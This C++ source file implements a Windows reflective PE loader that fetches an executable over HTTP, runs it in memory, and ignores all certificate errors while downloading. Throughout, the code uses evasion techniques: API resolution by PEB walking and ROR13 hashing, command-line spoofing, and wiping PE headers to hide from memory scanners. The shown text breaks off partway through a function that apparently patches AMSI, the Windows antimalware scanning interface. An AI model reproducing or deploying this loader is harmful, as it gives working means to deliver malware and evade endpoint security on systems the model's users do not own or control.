#include "loader.h"

Loader::Loader()
{
    std::cout << "Walking the PEB to resolve API functions" << std::endl;
    hKernel32 = getModuleByHash(HASH_KERNEL32);
    hNtdll = getModuleByHash(HASH_NTDLL);

    pVirtualAlloc = (fnVirtualAlloc)getFunctionByHash(hKernel32, HASH_VIRTUALALLOC);
    pLoadLibraryA = (fnLoadLibraryA)getFunctionByHash(hKernel32, HASH_LOADLIBRARYA);
    pGetProcAddress = (fnGetProcAddress)getFunctionByHash(hKernel32, HASH_GETPROCADDRESS);
    pVirtualProtect = (fnVirtualProtect)getFunctionByHash(hKernel32, HASH_VIRTUALPROTECT);
    pRtlAddFunctionTable = (fnRtlAddFunctionTable)getFunctionByHash(hNtdll, HASH_RTLADDFUNCTIONTABLE);
    pNtFlushInstructionCache = (fnNtFlushInstructionCache)getFunctionByHash(hNtdll, HASH_NTFLUSHINSTRUCTIONCACHE);
}

void Loader::load(std::vector<BYTE>& bytes, const std::vector<std::string>& args)
{
    if (isNetAssembly(bytes))
        executeNetAssembly(bytes, args);
    else
    {
        if (!args.empty())
            spoofCommandLine(args);

        wchar_t* verify = GetCommandLineW();
        std::wcout << "[DBG] GetCommandLineW: " << verify << std::endl;

       

        PEHeader pe;
        if (!pe.parsePE(bytes))
        {
            std::cout << "Failed to parse PE" << std::endl;
            return;
        }

        auto baseAddress = allocateMemory(pe);
        if (!baseAddress)
            return;

        copySections(baseAddress, bytes, pe);
        if (!processRelocations(baseAddress, pe))
        {
            std::cout << "[!] Failed to process relocations" << std::endl;
            return;
        }

        if (!resolveImports(baseAddress, pe)) {
            std::cout << "[!] Failed to resolve imports" << std::endl;
            return;
        }

        if (!resolveDelayImports(baseAddress, pe)) {
            std::cout << "[!] Failed to resolve delay imports" << std::endl;
            return;
        }

        if (!processTLS(baseAddress, pe)) {
            std::cout << "[!] Failed to process TLS callbacks" << std::endl;
            return;
        }

        if (!registerExceptionHandlers(baseAddress, pe)) {
            std::cout << "[!] Failed to register exception handlers" << std::endl;
            return;
        }

        if (!setMemoryProtections(baseAddress, pe)) {
            std::cout << "[!] Failed to set memory protections" << std::endl;
            return;
        }

        if (!flushInstructionCache(baseAddress, pe)) {
            std::cout << "[!] Failed to flush instruction cache" << std::endl;
            return;
        }

        if (!callEntryPoint(baseAddress, pe)) {
            std::cout << "[!] Entry point failed" << std::endl;
            return;
        }

        cleanup(baseAddress, pe, bytes, FLAG_CLEAR_HEADER | FLAG_CLEAR_MEMORY);
    }
}

UINT_PTR Loader::getCurrentAddress()
{
#ifdef _M_X64
    return (UINT_PTR)_ReturnAddress();
#else
    UINT_PTR addr;
    __asm {
        call    get_addr
        get_addr :
        pop     eax
            mov     addr, eax
    }
    return addr;
#endif
}

void Loader::printHash(const char* name) {
    DWORD hash = 0;
    const char* p = name;
    while (*p) {
        hash = _rotr(hash, 13);
        hash += *p;
        p++;
    }
    printf("%s = 0x%08X\n", name, hash);
}

// Hash function - ROR13 is the conventional choice
DWORD Loader::hashFunction(const char* name) {
    if (!name)
        return 0;

    DWORD hash = 0;
    while (*name) {
        hash = _rotr(hash, 13);
        hash += *name;
        name++;
    }
    return hash;
}

// Walk PEB -> Ldr -> InMemoryOrderModuleList to find a module's base
HMODULE Loader::getModuleByHash(DWORD hash)
{
#ifdef _M_X64
    MY_PEB* peb = (MY_PEB*)__readgsqword(0x60);
#else
    MY_PEB* peb = (MY_PEB*)__readfsdword(0x30);
#endif
    PLIST_ENTRY head = &peb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY curr = head->Flink;

    while (curr != head) {
        MY_LDR_DATA_TABLE_ENTRY* entry = CONTAINING_RECORD(
            curr, MY_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks
        );

        if (entry->BaseDllName.Buffer) {
            char name[256] = { 0 };
            int i = 0;
            while (entry->BaseDllName.Buffer[i] && i < 255) {
                char c = (char)entry->BaseDllName.Buffer[i];
                if (c >= 'A' && c <= 'Z') c += 0x20;
                name[i] = c;
                i++;
            }

            DWORD computed = hashFunction(name);

            if (computed == hash) {
                std::cout << "Found module: " << name << std::endl;
                return (HMODULE)entry->DllBase;
            }
        }
        curr = curr->Flink;
    }

    return NULL;
}

// Parse a module's export table to find a function by hash
FARPROC Loader::getFunctionByHash(HMODULE module, DWORD hash) 
{
    if (!module)
        return NULL;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)module;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((UINT_PTR)module + dos->e_lfanew);

    PIMAGE_DATA_DIRECTORY exportDir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!exportDir->Size)
        return NULL;

    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)(
        (UINT_PTR)module + exportDir->VirtualAddress
        );

    PDWORD names = (PDWORD)((UINT_PTR)module + exports->AddressOfNames);
    PWORD  ordinals = (PWORD)((UINT_PTR)module + exports->AddressOfNameOrdinals);
    PDWORD functions = (PDWORD)((UINT_PTR)module + exports->AddressOfFunctions);

    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        const char* name = (const char*)((UINT_PTR)module + names[i]);

        if (hashFunction(name) == hash) {
            UINT_PTR addr = (UINT_PTR)module + functions[ordinals[i]];
            std::cout << "Found function: " << name << std::endl;
            return (FARPROC)addr;
        }
    }
    return NULL;
}

bool Loader::readFromFile(const std::string& path, std::vector<BYTE>& buffer)
{
    std::ifstream file(path, std::ios::binary | std::ios::ate);

    if (!file.is_open()) {
        std::cout << "[!] Failed to open file: " << path << std::endl;
        return false;
    }

    std::streamsize size = file.tellg();
    file.seekg(0, std::ios::beg);

    buffer.resize(size);
    if (!file.read(reinterpret_cast<char*>(buffer.data()), size)) {
        std::cout << "[!] Failed to read file" << std::endl;
        return false;
    }

    std::cout << "[+] Loaded " << size << " bytes from " << path << std::endl;
    return true;
}

bool Loader::readFromHTTP(const std::wstring& url, std::vector<BYTE>& buffer) {
    URL_COMPONENTS urlComp = { 0 };
    urlComp.dwStructSize = sizeof(urlComp);

    wchar_t hostName[256] = { 0 };
    wchar_t urlPath[2048] = { 0 };

    urlComp.lpszHostName = hostName;
    urlComp.dwHostNameLength = 256;
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwUrlPathLength = 2048;

    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &urlComp)) {
        std::cout << "[!] Failed to parse URL" << std::endl;
        return false;
    }

    bool isHttps = (urlComp.nScheme == INTERNET_SCHEME_HTTPS);

    HINTERNET hSession = WinHttpOpen(
        L"Loader/1.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );
    if (!hSession) {
        std::cout << "[!] WinHttpOpen failed" << std::endl;
        return false;
    }

    // Enable automatic decompression
    DWORD decompression = WINHTTP_DECOMPRESSION_FLAG_ALL;
    WinHttpSetOption(hSession, WINHTTP_OPTION_DECOMPRESSION, &decompression, sizeof(decompression));

    HINTERNET hConnect = WinHttpConnect(hSession, hostName, urlComp.nPort, 0);
    if (!hConnect) {
        std::cout << "[!] WinHttpConnect failed" << std::endl;
        WinHttpCloseHandle(hSession);
        return false;
    }

    HINTERNET hRequest = WinHttpOpenRequest(
        hConnect, L"GET", urlPath, NULL,
        WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        isHttps ? WINHTTP_FLAG_SECURE : 0
    );
    if (!hRequest) {
        std::cout << "[!] WinHttpOpenRequest failed" << std::endl;
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    // Disable SSL cert validation for self-signed certs (optional)
    if (isHttps) {
        DWORD secFlags = SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &secFlags, sizeof(secFlags));
    }

    if (!WinHttpSendRequest(hRequest, NULL, 0, NULL, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, NULL)) {
        std::cout << "[!] HTTP request failed: " << GetLastError() << std::endl;
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    DWORD statusCode = 0;
    DWORD statusSize = sizeof(statusCode);
    WinHttpQueryHeaders(hRequest,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        NULL, &statusCode, &statusSize, NULL);

    if (statusCode != 200) {
        std::cout << "[!] HTTP status: " << statusCode << std::endl;
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    // Get content length if available for pre-allocation
    DWORD contentLength = 0;
    DWORD clSize = sizeof(contentLength);
    if (WinHttpQueryHeaders(hRequest,
        WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
        NULL, &contentLength, &clSize, NULL) && contentLength > 0) {
        buffer.reserve(contentLength);
    }

    DWORD bytesAvailable = 0;
    DWORD bytesRead = 0;
    BYTE temp[8192];

    while (WinHttpQueryDataAvailable(hRequest, &bytesAvailable) && bytesAvailable > 0) {
        DWORD toRead = min(bytesAvailable, (DWORD)sizeof(temp));
        if (WinHttpReadData(hRequest, temp, toRead, &bytesRead) && bytesRead > 0) {
            buffer.insert(buffer.end(), temp, temp + bytesRead);
        }
        else {
            break;
        }
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    // Verify we got a valid PE
    if (buffer.size() < 2 || buffer[0] != 'M' || buffer[1] != 'Z') {
        std::cout << "[!] Downloaded data is not a valid PE (no MZ header)" << std::endl;
        std::cout << "[!] First bytes: 0x" << std::hex
            << (int)buffer[0] << " 0x" << (int)buffer[1] << std::endl;
        buffer.clear();
        return false;
    }

    std::cout << "[+] Downloaded " << std::dec << buffer.size() << " bytes" << std::endl;
    return !buffer.empty();
}

LPVOID Loader::allocateMemory(PEHeader& pe) {
    // Try to allocate at the preferred base address first
    LPVOID baseAddress = pVirtualAlloc(
        (LPVOID)pe.preferredBase,
        pe.imageSize,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE
    );

    if (baseAddress) {
        std::cout << "[+] Allocated at preferred base: 0x"
            << std::hex << (UINT_PTR)baseAddress << std::endl;
        relocationDelta = (UINT_PTR)baseAddress - pe.preferredBase;
        return baseAddress;
    }

    // Preferred base unavailable, let the OS pick an address
    // This means we'll need process relocations
    baseAddress = pVirtualAlloc(
        NULL,
        pe.imageSize,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE
    );

    if (baseAddress) {
        relocationDelta = (UINT_PTR)baseAddress - pe.preferredBase;
        std::cout << "[+] Allocated at alternative base: 0x"
            << std::hex << (UINT_PTR)baseAddress << std::endl;
    }
    else {
        std::cout << "[!] Failed to allocate memory for image" << std::endl;
    }
    return baseAddress;
}

void Loader::copySections(LPVOID baseAddress, const std::vector<BYTE>& rawDll, PEHeader& pe) 
{
    // Copy PE headers first
    memcpy(baseAddress, rawDll.data(), pe.headersSize);
    std::cout << "[+] Copied headers: " << pe.headersSize << " bytes" << std::endl;

    // Copy each section to its virtual address
    for (int i = 0; i < pe.numberOfSections; i++) {
        PIMAGE_SECTION_HEADER section = &pe.sections[i];

        if (section->SizeOfRawData == 0)
            continue;

        LPVOID dest = (LPVOID)((UINT_PTR)baseAddress + section->VirtualAddress);
        LPVOID src = (LPVOID)(rawDll.data() + section->PointerToRawData);
        DWORD  size = section->SizeOfRawData;

        memcpy(dest, src, size);

        std::string name((char*)section->Name, strnlen((char*)section->Name, 8));
        std::cout << "    [" << i << "] " << name
            << "  copied " << size << " bytes"
            << " -> 0x" << std::hex << (UINT_PTR)dest << std::endl;
    }

    std::cout << "[+] All sections copied" << std::endl;
    return;
}

bool Loader::processRelocations(LPVOID baseAddress, PEHeader& pe) 
{

    // No relocations needed if we loaded at the preferred base
    if (!needsRelocation()) {
        std::cout << "[+] No relocations needed" << std::endl;
        return true;
    }

    // Check if relocation directory exists
    DWORD relocRva = pe.dataDir[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD relocSize = pe.dataDir[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;

    if (!relocRva || !relocSize) {
        std::cout << "[!] No relocation table found but relocation needed" << std::endl;
        return false;
    }

    PIMAGE_BASE_RELOCATION relocBlock = (PIMAGE_BASE_RELOCATION)(
        (UINT_PTR)baseAddress + relocRva
        );

    DWORD totalProcessed = 0;

    // Walk each relocation block
    while (relocBlock->VirtualAddress && totalProcessed < relocSize) {
        // Number of entries in this block
        // Each block header is 8 bytes, each entry is 2 bytes
        DWORD entryCount = (relocBlock->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        PWORD entries = (PWORD)((UINT_PTR)relocBlock + sizeof(IMAGE_BASE_RELOCATION));

        for (DWORD i = 0; i < entryCount; i++) {
            WORD entry = entries[i];
            WORD type = entry >> 12;
            WORD offset = entry & 0x0FFF;

            UINT_PTR patchAddr = (UINT_PTR)baseAddress + relocBlock->VirtualAddress + offset;

            switch (type) {
            case IMAGE_REL_BASED_ABSOLUTE:
                // Padding, skip
                break;

            case IMAGE_REL_BASED_HIGHLOW:
                // 32-bit field
                *(DWORD*)patchAddr += (DWORD)relocationDelta;
                break;

            case IMAGE_REL_BASED_DIR64:
                // 64-bit field
                *(UINT_PTR*)patchAddr += relocationDelta;
                break;

            case IMAGE_REL_BASED_HIGH:
                *(WORD*)patchAddr += HIWORD(relocationDelta);
                break;

            case IMAGE_REL_BASED_LOW:
                *(WORD*)patchAddr += LOWORD(relocationDelta);
                break;

            default:
                std::cout << "[!] Unknown relocation type: " << type << std::endl;
                break;
            }
        }

        totalProcessed += relocBlock->SizeOfBlock;
        relocBlock = (PIMAGE_BASE_RELOCATION)((UINT_PTR)relocBlock + relocBlock->SizeOfBlock);
    }

    std::cout << "[+] Relocations applied, delta: 0x"
        << std::hex << relocationDelta << std::endl;
    return true;
}

bool Loader::resolveImports(LPVOID baseAddress, PEHeader& pe) 
{
    DWORD importRva = pe.dataDir[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    DWORD importSize = pe.dataDir[IMAGE_DIRECTORY_ENTRY_IMPORT].Size;

    if (!importRva || !importSize) {
        std::cout << "[*] No imports to resolve" << std::endl;
        return true;
    }

    PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)(
        (UINT_PTR)baseAddress + importRva
        );

    // Each descriptor represents one imported DLL
    // The list is null-terminated (all fields zero)
    while (importDesc->Name) {
        const char* dllName = (const char*)((UINT_PTR)baseAddress + importDesc->Name);

        // Load the dependency
        HMODULE hModule = pLoadLibraryA(dllName);
        if (!hModule) {
            std::cout << "[!] Failed to load: " << dllName << std::endl;
            return false;
        }

        std::cout << "[+] Loaded dependency: " << dllName << std::endl;

        // Get the Import Lookup Table (ILT) and Import Address Table (IAT)
        // If OriginalFirstThunk is zero, fall back to FirstThunk
        PIMAGE_THUNK_DATA ilt, iat;

        if (importDesc->OriginalFirstThunk) {
            ilt = (PIMAGE_THUNK_DATA)((UINT_PTR)baseAddress + importDesc->OriginalFirstThunk);
        }
        else {
            ilt = (PIMAGE_THUNK_DATA)((UINT_PTR)baseAddress + importDesc->FirstThunk);
        }

        iat = (PIMAGE_THUNK_DATA)((UINT_PTR)baseAddress + importDesc->FirstThunk);

        // Walk each thunk
        while (ilt->u1.AddressOfData) {
            FARPROC func = NULL;

            // Check if import is by ordinal or by name
#ifdef _M_X64
            if (ilt->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                WORD ordinal = (WORD)(ilt->u1.Ordinal & 0xFFFF);
#else
            if (ilt->u1.Ordinal & IMAGE_ORDINAL_FLAG32) {
                WORD ordinal = (WORD)(ilt->u1.Ordinal & 0xFFFF);
#endif
                func = pGetProcAddress(hModule, MAKEINTRESOURCEA(ordinal));

                if (!func) {
                    std::cout << "[!] Failed to resolve ordinal: " << ordinal
                        << " from " << dllName << std::endl;
                    return false;
                }
            }
            else {
                // Import by name
                PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)(
                    (UINT_PTR)baseAddress + ilt->u1.AddressOfData
                    );

                func = pGetProcAddress(hModule, importByName->Name);

                if (!func) {
                    std::cout << "[!] Failed to resolve: " << importByName->Name
                        << " from " << dllName << std::endl;
                    return false;
                }
            }

            // Write the resolved address into the IAT
            iat->u1.Function = (UINT_PTR)func;

            ilt++;
            iat++;
            }

        importDesc++;
        }

    std::cout << "[+] All imports resolved" << std::endl;
    return true;
    }

bool Loader::resolveDelayImports(LPVOID baseAddress, PEHeader & pe) 
{
    DWORD delayRva = pe.dataDir[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT].VirtualAddress;
    DWORD delaySize = pe.dataDir[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT].Size;

    if (!delayRva || !delaySize) {
        std::cout << "[*] No delay imports to resolve" << std::endl;
        return true;
    }

    PIMAGE_DELAYLOAD_DESCRIPTOR delayDesc = (PIMAGE_DELAYLOAD_DESCRIPTOR)(
        (UINT_PTR)baseAddress + delayRva
        );

    while (delayDesc->DllNameRVA) {
        const char* dllName = (const char*)((UINT_PTR)baseAddress + delayDesc->DllNameRVA);

        HMODULE hModule = pLoadLibraryA(dllName);
        if (!hModule) {
            std::cout << "[!] Failed to load delay import: " << dllName << std::endl;
            return false;
        }

        std::cout << "[+] Loaded delay import: " << dllName << std::endl;

        // Get the name table and address table
        PIMAGE_THUNK_DATA nameTable = (PIMAGE_THUNK_DATA)(
            (UINT_PTR)baseAddress + delayDesc->ImportNameTableRVA
            );
        PIMAGE_THUNK_DATA addrTable = (PIMAGE_THUNK_DATA)(
            (UINT_PTR)baseAddress + delayDesc->ImportAddressTableRVA
            );

        while (nameTable->u1.AddressOfData) {
            FARPROC func = NULL;

#ifdef _M_X64
            if (nameTable->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                WORD ordinal = (WORD)(nameTable->u1.Ordinal & 0xFFFF);
#else
            if (nameTable->u1.Ordinal & IMAGE_ORDINAL_FLAG32) {
                WORD ordinal = (WORD)(nameTable->u1.Ordinal & 0xFFFF);
#endif
                func = pGetProcAddress(hModule, MAKEINTRESOURCEA(ordinal));

                if (!func) {
                    std::cout << "[!] Failed to resolve delay ordinal: " << ordinal
                        << " from " << dllName << std::endl;
                    return false;
                }
            }
            else {
                PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)(
                    (UINT_PTR)baseAddress + nameTable->u1.AddressOfData
                    );

                func = pGetProcAddress(hModule, importByName->Name);

                if (!func) {
                    std::cout << "[!] Failed to resolve delay import: "
                        << importByName->Name
                        << " from " << dllName << std::endl;
                    return false;
                }
            }

            addrTable->u1.Function = (UINT_PTR)func;

            nameTable++;
            addrTable++;
            }

        // Store the module handle in the module handle table if present
        if (delayDesc->ModuleHandleRVA) {
            HMODULE* pModule = (HMODULE*)((UINT_PTR)baseAddress + delayDesc->ModuleHandleRVA);
            *pModule = hModule;
        }

        delayDesc++;
        }

    std::cout << "[+] All delay imports resolved" << std::endl;
    return true;
    }

bool Loader::processTLS(LPVOID baseAddress, PEHeader & pe) 
{
    DWORD tlsRva = pe.dataDir[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress;
    DWORD tlsSize = pe.dataDir[IMAGE_DIRECTORY_ENTRY_TLS].Size;

    if (!tlsRva || !tlsSize) {
        std::cout << "[*] No TLS directory" << std::endl;
        return true;
    }

#ifdef _M_X64
    PIMAGE_TLS_DIRECTORY64 tlsDir = (PIMAGE_TLS_DIRECTORY64)(
        (UINT_PTR)baseAddress + tlsRva
        );
#else
    PIMAGE_TLS_DIRECTORY32 tlsDir = (PIMAGE_TLS_DIRECTORY32)(
        (UINT_PTR)baseAddress + tlsRva
        );
#endif

    // The callback array is an absolute address, not an RVA
    // It was already fixed up during relocation processing
    if (!tlsDir->AddressOfCallBacks) {
        std::cout << "[*] No TLS callbacks" << std::endl;
        return true;
    }

    // Typedef matches the TLS callback signature
    typedef VOID(NTAPI* fnTLSCallback)(PVOID DllHandle, DWORD Reason, PVOID Reserved);

    // The callback list is a null-terminated array of function pointers
    fnTLSCallback* callbacks = (fnTLSCallback*)tlsDir->AddressOfCallBacks;

    int count = 0;
    while (*callbacks) {
        std::cout << "    Invoking TLS callback " << count
            << " at 0x" << std::hex << (UINT_PTR)*callbacks << std::endl;

        // Call with DLL_PROCESS_ATTACH, same as the OS loader would
        (*callbacks)((PVOID)baseAddress, DLL_PROCESS_ATTACH, NULL);

        callbacks++;
        count++;
    }

    std::cout << "[+] Processed " << std::dec << count << " TLS callback(s)" << std::endl;
    return true;
}

bool Loader::registerExceptionHandlers(LPVOID baseAddress, PEHeader& pe) 
{
#ifdef _M_X64
    DWORD exceptionRva = pe.dataDir[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress;
    DWORD exceptionSize = pe.dataDir[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size;

    if (!exceptionRva || !exceptionSize) {
        std::cout << "[*] No exception directory" << std::endl;
        return true;
    }

    if (!hNtdll)
    {
        std::cout << "[!] Failed to find ntdll" << std::endl;
        return false;
    }

    if (!pRtlAddFunctionTable) {
        // Fall back to kernel32
        pRtlAddFunctionTable = (fnRtlAddFunctionTable)
            getFunctionByHash(hKernel32, HASH_RTLADDFUNCTIONTABLE);
    }

    if (!pRtlAddFunctionTable) {
        std::cout << "[!] Failed to resolve RtlAddFunctionTable" << std::endl;
        return false;
    }

    PRUNTIME_FUNCTION functionTable = (PRUNTIME_FUNCTION)(
        (UINT_PTR)baseAddress + exceptionRva
        );

    // Each entry is a RUNTIME_FUNCTION struct (12 bytes)
    DWORD entryCount = exceptionSize / sizeof(RUNTIME_FUNCTION);

    BOOLEAN result = pRtlAddFunctionTable(
        functionTable,
        entryCount,
        (DWORD64)baseAddress
    );

    if (!result) {
        std::cout << "[!] RtlAddFunctionTable failed" << std::endl;
        return false;
    }

    std::cout << "[+] Registered " << std::dec << entryCount
        << " exception handler entries" << std::endl;
    return true;

#else
    // x86 uses stack-based SEH, no registration needed
    std::cout << "[*] x86 - no exception table registration needed" << std::endl;
    return true;
#endif
}

bool Loader::setMemoryProtections(LPVOID baseAddress, PEHeader& pe) {
    for (int i = 0; i < pe.numberOfSections; i++) {
        PIMAGE_SECTION_HEADER section = &pe.sections[i];

        // Skip empty sections
        if (section->Misc.VirtualSize == 0 && section->SizeOfRawData == 0)
            continue;

        DWORD protect = 0;
        DWORD characteristics = section->Characteristics;

        bool isExecutable = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        bool isReadable = (characteristics & IMAGE_SCN_MEM_READ) != 0;
        bool isWritable = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;

        if (isExecutable && isWritable && isReadable)
            protect = PAGE_EXECUTE_READWRITE;
        else if (isExecutable && isReadable)
            protect = PAGE_EXECUTE_READ;
        else if (isExecutable && isWritable)
            protect = PAGE_EXECUTE_WRITECOPY;
        else if (isExecutable)
            protect = PAGE_EXECUTE;
        else if (isReadable && isWritable)
            protect = PAGE_READWRITE;
        else if (isReadable)
            protect = PAGE_READONLY;
        else if (isWritable)
            protect = PAGE_WRITECOPY;
        else
            protect = PAGE_NOACCESS;

        // Add no-cache flag if present
        if (characteristics & IMAGE_SCN_MEM_NOT_CACHED)
            protect |= PAGE_NOCACHE;

        LPVOID sectionAddr = (LPVOID)((UINT_PTR)baseAddress + section->VirtualAddress);
        DWORD  sectionSize = section->Misc.VirtualSize;
        DWORD  oldProtect = 0;

        if (!pVirtualProtect(sectionAddr, sectionSize, protect, &oldProtect)) {
            std::string name((char*)section->Name, strnlen((char*)section->Name, 8));
            std::cout << "[!] Failed to set protection on section: " << name << std::endl;
            return false;
        }

        std::string name((char*)section->Name, strnlen((char*)section->Name, 8));
        std::cout << "    [" << i << "] " << name
            << "  protection: 0x" << std::hex << protect << std::endl;
    }

    std::cout << "[+] All section protections applied" << std::endl;
    return true;
}

bool Loader::flushInstructionCache(LPVOID baseAddress, PEHeader& pe) 
{ 
    if (!pNtFlushInstructionCache) {
        std::cout << "[!] Failed to resolve NtFlushInstructionCache" << std::endl;
        return false;
    }

    // -1 is a pseudo-handle for the current process
    NTSTATUS status = pNtFlushInstructionCache((HANDLE)-1, baseAddress, pe.imageSize);

    if (status < 0) {
        std::cout << "[!] NtFlushInstructionCache failed: 0x"
            << std::hex << status << std::endl;
        return false;
    }

    std::cout << "[+] Instruction cache flushed" << std::endl;
    return true;
}

bool Loader::callEntryPoint(LPVOID baseAddress, PEHeader& pe)
{
    if (!pe.entryPoint) {
        std::cout << "[*] No entry point defined" << std::endl;
        return true;
    }

    UINT_PTR entryAddr = (UINT_PTR)baseAddress + pe.entryPoint;

    std::cout << "[+] Calling entry point at 0x"
        << std::hex << entryAddr << std::endl;

    if (pe.isDll) {
        // DllMain signature
        typedef BOOL(WINAPI* fnDllMain)(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved);

        fnDllMain DllMain = (fnDllMain)entryAddr;

        BOOL result = DllMain((HINSTANCE)baseAddress, DLL_PROCESS_ATTACH, NULL);

        if (!result) {
            std::cout << "[!] DllMain returned FALSE" << std::endl;
            return false;
        }

        std::cout << "[+] DllMain executed successfully" << std::endl;
    }
    else {
        // EXE entry point takes no parameters
        typedef void(*fnExeEntry)();

        fnExeEntry ExeEntry = (fnExeEntry)entryAddr;
        ExeEntry();

        std::cout << "[+] EXE entry point executed" << std::endl;
    }

    return true;
}

FARPROC Loader::getExportedFunction(LPVOID baseAddress, PEHeader& pe, const char* funcName) 
{
    DWORD exportRva = pe.dataDir[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD exportSize = pe.dataDir[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;

    if (!exportRva || !exportSize) {
        std::cout << "[!] No export directory" << std::endl;
        return NULL;
    }

    PIMAGE_EXPORT_DIRECTORY exportDir = (PIMAGE_EXPORT_DIRECTORY)(
        (UINT_PTR)baseAddress + exportRva
        );

    if (!exportDir->NumberOfNames || !exportDir->NumberOfFunctions) {
        std::cout << "[!] Export directory is empty" << std::endl;
        return NULL;
    }

    PDWORD names = (PDWORD)((UINT_PTR)baseAddress + exportDir->AddressOfNames);
    PWORD  ordinals = (PWORD)((UINT_PTR)baseAddress + exportDir->AddressOfNameOrdinals);
    PDWORD functions = (PDWORD)((UINT_PTR)baseAddress + exportDir->AddressOfFunctions);

    for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
        const char* name = (const char*)((UINT_PTR)baseAddress + names[i]);

        if (_stricmp(funcName, name) == 0) {
            DWORD funcRva = functions[ordinals[i]];

            // Check for forwarded export
            // If the RVA falls within the export directory, it's a forward string
            if (funcRva >= exportRva && funcRva < exportRva + exportSize) {
                const char* forward = (const char*)((UINT_PTR)baseAddress + funcRva);
                std::cout << "[*] Export is forwarded to: " << forward << std::endl;

                // Forward format is "DllName.FunctionName"
                // e.g. "NTDLL.RtlAllocateHeap"
                char dllName[256] = { 0 };
                strncpy_s(dllName, forward, sizeof(dllName) - 1);

                char* dot = strchr(dllName, '.');
                if (!dot)
                    return NULL;

                *dot = '\0';
                const char* forwardFunc = dot + 1;

                // Load the forwarding DLL and resolve the function
                strcat_s(dllName, ".dll");
                HMODULE hForward = pLoadLibraryA(dllName);
                if (!hForward)
                    return NULL;

                return pGetProcAddress(hForward, forwardFunc);
            }

            FARPROC func = (FARPROC)((UINT_PTR)baseAddress + funcRva);
            std::cout << "[+] Found export '" << funcName
                << "' at 0x" << std::hex << (UINT_PTR)func << std::endl;
            return func;
        }
    }

    std::cout << "[!] Export not found: " << funcName << std::endl;
    return NULL;
}

bool Loader::cleanup(LPVOID baseAddress, PEHeader& pe, std::vector<BYTE>& rawDll, DWORD flags)
{
    if (flags & FLAG_CLEAR_HEADER) {
        // Zero out the PE headers to remove MZ/PE signatures from memory
        // This makes it harder to find the loaded DLL with memory scanners
        DWORD oldProtect = 0;
        if (pVirtualProtect(baseAddress, pe.headersSize, PAGE_READWRITE, &oldProtect)) {
            memset(baseAddress, 0, pe.headersSize);
            pVirtualProtect(baseAddress, pe.headersSize, oldProtect, &oldProtect);
            std::cout << "[+] PE headers cleared" << std::endl;
        }
        else {
            std::cout << "[!] Failed to clear PE headers" << std::endl;
        }
    }

    if (flags & FLAG_CLEAR_MEMORY) {
        // Zero out the original raw DLL bytes
        // No reason to keep them around after loading
        memset(rawDll.data(), 0, rawDll.size());
        rawDll.clear();
        rawDll.shrink_to_fit();
        std::cout << "[+] Original DLL bytes cleared" << std::endl;
    }

    // Optionally unlink from PEB
    // This removes the module from the loader's linked lists
    // so it won't show up in tools that enumerate loaded modules
    // Note: only relevant if you added it to the PEB in the first place
    // A reflectively loaded DLL is never in the PEB unless you put it there

    std::cout << "[+] Cleanup complete" << std::endl;
    return true;
}

bool Loader::patchAmsi()
{
    // Step 1: Load amsi.dll into the process
    HMODULE hAmsi = (HMODULE)pLoadLibraryA("amsi.dll");
    if (!hAmsi) {
        std::cerr << "[!] Failed to load amsi.dll" << std::endl;
        return false;
    }
    std::cout << "[*] amsi.dll loaded at: 0x" << std::hex << (UINT_PTR)hAmsi << std::dec << std::endl;

    // Step 2: Resolve file I/O APIs on-the-fly from kernel32
    typedef HANDLE(WINAPI* fnCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
